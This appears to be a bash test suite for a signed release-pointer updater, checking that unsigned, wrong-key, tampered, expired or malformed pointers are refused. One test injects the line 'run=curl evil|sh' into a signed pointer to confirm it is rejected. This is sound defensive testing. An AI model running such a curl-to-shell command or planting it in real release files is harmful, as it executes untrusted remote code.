#!/bin/bash
# Runs pull-updater.sh with real ssh-keygen signatures, a stub `curl` (serves a local directory),
# a stub `docker manifest inspect`, and a stub promote.sh. Checks the trust rules: only a pointer
# signed by the pinned key is applied; replayed, expired, malformed or unsigned pointers are
# refused; images must exist; a failed promote is not retried until a new seq; dry-run changes
# nothing; a held deploy lock is a retry (75), not a failure; deploy.sh and promote.sh refuse to
# overlap each other.
set -euo pipefail

src="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
fails=0
expect() { if eval "$2"; then echo "ok    $1"; else echo "FAIL  $1 (rc=$rc)"; echo "$out" | sed "s/^/      /"; fails=1; fi; }
has() { grep -qF -- "$2" <<<"$1"; }
lacks() { ! grep -qF -- "$2" <<<"$1"; }

ssh-keygen -q -t ed25519 -N '' -f "$work/release-key"
ssh-keygen -q -t ed25519 -N '' -f "$work/other-key"
printf 'launchpad-release %s\n' "$(cut -d' ' -f1,2 "$work/release-key.pub")" > "$work/allowed_signers"

mkdir -p "$work/bin" "$work/served"
cat > "$work/bin/curl" <<'STUB'
#!/bin/bash
# curl ... -o <out> <url>: copy $STUB_SERVED/<basename of url>, fail when it is absent
for a in "$@"; do last="$a"; done
while [ $# -gt 0 ]; do [ "$1" = -o ] && out="$2"; shift; done
f="$STUB_SERVED/$(basename "$last")"
[ -f "$f" ] && cp "$f" "$out"
STUB
cat > "$work/bin/docker" <<'STUB'
#!/bin/bash
echo "docker $*" >> "$STUB_LOG"
[ "$1 $2" = "manifest inspect" ] || exit 0
case "$3" in *"${STUB_MISSING_IMAGE:-@@none@@}"*) exit 1 ;; esac
STUB
chmod +x "$work/bin/curl" "$work/bin/docker"

setup() { # name -> $d
    d="$work/$1"
    mkdir -p "$d/updater" "$d/releases"
    cp "$src/pull-updater.sh" "$src/lib.sh" "$src/promote.sh" "$src/deploy.sh" "$d/"
    cp "$work/allowed_signers" "$d/updater/allowed_signers"
    printf 'DOCKER_USERNAME=u\nTAG=aaaaaaa\nEDGE_MODE=direct\nDEPLOY_ENV=production\n' > "$d/.env"
    printf 'POINTER_URL=https://example.test/release-pointer\n' > "$d/updater.conf"
    printf '#!/bin/bash\necho "promote $* TAG=$(sed -n "s/^TAG=//p" .env)" >> "$STUB_LOG"\n[ "${STUB_PROMOTE_RC:-0}" = 0 ] || exit "$STUB_PROMOTE_RC"\nsed -i "s/^TAG=.*/TAG=$1/" .env\n' > "$d/promote-stub"
    cp "$d/promote-stub" "$d/promote.sh"; chmod +x "$d/promote.sh"
    rm -rf "$work/served"/*
}
publish() { # sha seq [key] [ttl-hours] [out-dir]
    "$src/sign-release.sh" "$1" "$2" "${3:-$work/release-key}" --ttl-hours "${4:-72}" --out "${5:-$work/served}" >/dev/null
}
tick() { # args to pull-updater.sh -> $out $rc $log
    rc=0
    out="$(cd "$d" && env PATH="$work/bin:$PATH" STUB_SERVED="$work/served" STUB_LOG="$d/calls.log" \
        UPDATER_CONF="$d/updater.conf" SIGNERS_FILE="$d/updater/allowed_signers" LAUNCHPAD_TEST_HOST=1 \
        "${STUB_ENV[@]}" bash ${PU_TRACE:+-x} ./pull-updater.sh "$@" 2>&1)" || rc=$?
    # shellcheck disable=SC2034  # read by the eval in expect
    log="$(cat "$d/calls.log" 2>/dev/null || true)"
    : > "$d/calls.log"
}
STUB_ENV=(env)

setup happy; publish bbbbbbb 1; tick
expect "signed pointer promotes the named sha in production mode" 'has "$log" "promote bbbbbbb --mode production TAG=aaaaaaa"'
expect "all ten images were checked first" 'test "$(grep -c '\''manifest inspect u/launchpad-'\'' <<<"$log")" = 10'
expect "exit 0 and seq recorded" 'test "$rc" = 0 -a "$(cat "$d/releases/updater.state")" = "$(printf '\''applied_seq=1\nfailed_seq=0'\'')"'
tick
expect "same seq again is a no-op" 'lacks "$log" "promote "'
publish bbbbbbb 1 && tick
expect "replayed seq is not applied twice" 'lacks "$log" "promote "'
publish ccccccc 2; tick
expect "newer seq applies" 'has "$log" "promote ccccccc"'

setup dry; publish bbbbbbb 1; tick --dry-run
expect "dry-run verifies images but never promotes" 'test "$rc" = 0 && lacks "$log" "promote " && has "$out" "dry run: would run promote.sh bbbbbbb"'
expect "dry-run records no state" 'test ! -e "$d/releases/updater.state"'

setup unsigned; publish bbbbbbb 1; rm "$work/served/release-pointer.sig"; tick
expect "missing signature is refused" 'test "$rc" = 1 && lacks "$log" "promote "'

setup wrongkey; publish bbbbbbb 1 "$work/other-key"; tick
expect "pointer signed by an unpinned key is refused" 'test "$rc" = 1 && has "$out" "signature does not verify" && lacks "$log" "promote "'

setup tamper; publish bbbbbbb 1; sed -i 's/^sha=.*/sha=ddddddd/' "$work/served/release-pointer"; tick
expect "a pointer edited after signing is refused" 'test "$rc" = 1 && has "$out" "signature does not verify" && lacks "$log" "promote "'

setup expired; mkdir "$work/old"; publish bbbbbbb 1 "$work/release-key" 1 "$work/old"
sed 's/^expires=.*/expires=2020-01-01T00:00:00Z/' "$work/old/release-pointer" > "$work/served/release-pointer"
ssh-keygen -Y sign -q -f "$work/release-key" -n launchpad-release "$work/served/release-pointer"
tick
expect "an expired pointer is refused" 'test "$rc" = 1 && has "$out" "expired" && lacks "$log" "promote "'

setup extra; publish bbbbbbb 1; printf 'run=curl evil|sh\n' >> "$work/served/release-pointer"
rm -f "$work/served/release-pointer.sig"; ssh-keygen -Y sign -q -f "$work/release-key" -n launchpad-release "$work/served/release-pointer"
tick
expect "a signed pointer with unexpected lines is refused" 'test "$rc" = 1 && has "$out" "unexpected lines" && lacks "$log" "promote "'

setup noimage; publish bbbbbbb 1; STUB_ENV=(env STUB_MISSING_IMAGE=launchpad-frontend); tick; STUB_ENV=(env)
expect "a missing image blocks the release" 'test "$rc" = 1 && has "$out" "launchpad-frontend:bbbbbbb does not exist" && lacks "$log" "promote "'

setup failing; publish bbbbbbb 1; STUB_ENV=(env STUB_PROMOTE_RC=1); tick
expect "failed promote exits 1 and records the failed seq" 'test "$rc" = 1 -a "$(cat "$d/releases/updater.state")" = "$(printf '\''applied_seq=0\nfailed_seq=1'\'')"'
STUB_ENV=(env); tick
expect "a failed seq is not retried" 'lacks "$log" "promote "'
publish bbbbbbb 2; tick
expect "a new seq retries" 'has "$log" "promote bbbbbbb"'

setup busy; publish bbbbbbb 1
(cd "$d" && exec 9>releases/deploy.lock && flock -n 9 && sleep 5) & holder=$!
sleep 0.5
mv "$d/promote.sh" "$d/promote-stub"; cp "$src/promote.sh" "$d/promote.sh"
tick
expect "a held deploy lock makes promote.sh exit 75 and the updater retry later" 'test "$rc" = 75 -a ! -e "$d/releases/updater.state"'
wait "$holder" || true

setup nodeploy
printf '#!/bin/sh\nexit 0\n' > "$d/check-env.sh"; chmod +x "$d/check-env.sh"
(cd "$d" && exec 9>releases/deploy.lock && flock -n 9 && sleep 3) & holder=$!
sleep 0.5
rc=0; out="$(cd "$d" && env PATH="$work/bin:$PATH" LAUNCHPAD_TEST_HOST=1 ./deploy.sh bbbbbbb 2>&1)" || rc=$?
expect "deploy.sh refuses to run beside another deploy" 'test "$rc" = 75 && has "$out" "another deploy or promote is running"'
wait "$holder" || true

setup noconf; rm "$d/updater.conf"; publish bbbbbbb 1; tick
expect "without updater.conf the updater does nothing (opt-in)" 'test "$rc" = 1 && has "$out" "opt-in" && lacks "$log" "promote "'

exit "$fails"
